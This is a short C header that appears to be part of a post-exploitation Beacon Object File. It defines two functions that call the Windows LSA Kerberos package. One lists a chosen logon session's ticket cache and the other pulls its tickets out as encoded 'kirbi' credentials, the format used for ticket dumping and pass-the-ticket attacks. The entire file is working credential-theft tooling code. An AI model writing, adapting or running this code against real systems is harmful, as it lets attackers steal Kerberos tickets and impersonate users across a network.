#pragma once

static NTSTATUS Ph_QueryCache(HANDLE hLsa, ULONG pkgId, const LUID* targetLuid,
                              PPH_CACHE_RESP* ppResp, PULONG pRespLen)
{
    PH_CACHE_REQ req;
    intZeroMemory(&req, sizeof(req));
    req.MessageType = (ULONG)PhKerbQueryTicketCacheEx2;
    if (targetLuid) req.LogonId = *targetLuid;

    NTSTATUS protoStatus = 0;
    NTSTATUS st = SECUR32$LsaCallAuthenticationPackage(
        hLsa, pkgId, &req, sizeof(req),
        (PVOID*)ppResp, pRespLen, &protoStatus);

    if (!NT_SUCCESS(st))          return st;
    if (!NT_SUCCESS(protoStatus)) return protoStatus;
    return 0;
}

static NTSTATUS Ph_RetrieveKirbi(HANDLE hLsa, ULONG pkgId, const LUID* targetLuid,
                                 const UNICODE_STRING* serverName,
                                 PPH_RETRIEVE_RESP* ppResp, PULONG pRespLen)
{
    USHORT nameLen = serverName ? serverName->Length : 0;
    ULONG  reqLen  = (ULONG)sizeof(PH_RETRIEVE_REQ) + nameLen;

    PPH_RETRIEVE_REQ req = (PPH_RETRIEVE_REQ)intAlloc(reqLen);
    if (!req) return STATUS_NO_MEMORY;

    req->MessageType    = (ULONG)PhKerbRetrieveEncodedTicket;
    if (targetLuid) req->LogonId = *targetLuid;
    req->TicketFlags    = 0;
    req->CacheOptions   = KERB_RETRIEVE_TICKET_USE_CACHE_ONLY | KERB_RETRIEVE_TICKET_AS_KERB_CRED;
    req->EncryptionType = 0;

    if (nameLen) {
        PUCHAR tail = (PUCHAR)req + sizeof(PH_RETRIEVE_REQ);
        MSVCRT$memcpy(tail, serverName->Buffer, nameLen);
        req->TargetName.Buffer        = (PWSTR)tail;
        req->TargetName.Length        = nameLen;
        req->TargetName.MaximumLength = nameLen;
    }

    NTSTATUS protoStatus = 0;
    NTSTATUS st = SECUR32$LsaCallAuthenticationPackage(
        hLsa, pkgId, req, reqLen,
        (PVOID*)ppResp, pRespLen, &protoStatus);

    intFree(req);

    if (!NT_SUCCESS(st))          return st;
    if (!NT_SUCCESS(protoStatus)) return protoStatus;
    return 0;
}
